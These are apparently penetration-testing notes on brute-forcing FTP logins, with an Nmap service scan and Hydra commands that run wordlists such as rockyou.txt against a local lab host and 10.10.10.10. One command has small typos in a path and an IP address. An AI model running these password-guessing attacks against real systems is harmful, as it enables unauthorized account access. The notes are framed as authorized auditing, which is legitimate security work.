---
icon: folder-open
description: >-
  FTP brute force testing notes for Hydra, Nmap service enumeration, credential
  validation, anonymous access checks, and authorized password auditing.
layout:
  description:
    visible: false
---

# FTP - Brute Force Attack

1. Run the following command with [Nmap](../../reconnaissance/nmap.md) to check the FTP version and look for known vulnerabilities:

```bash
nmap -sCV -p21 127.0.0.1
```

2. The installed version is **7.93** and no known vulnerabilities are detected.

<figure><img src="../../.gitbook/assets/Pasted image 20230808192334.png" alt=""><figcaption></figcaption></figure>

3. Run a brute force attack with **Hydra**. Lowercase `-l` or `-p` means the username or password is fixed; uppercase `-L` or `-P` means Hydra reads values from a file.

```bash
hydra -l jordan -P /usr/share/wordlists/rockyou.txt ftp://127.0.0.1 -t 15
```

4. Valid credentials are found.

<div data-full-width="false"><figure><img src="../../.gitbook/assets/Pasted image 20230808193422.png" alt=""><figcaption></figcaption></figure></div>

**FTP brute force with common user and password wordlists**

{% code overflow="wrap" %}
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-frameword/data/wordlists/unix_passwords.txt 10.10.10.10. -t 4 ftp
```
{% endcode %}
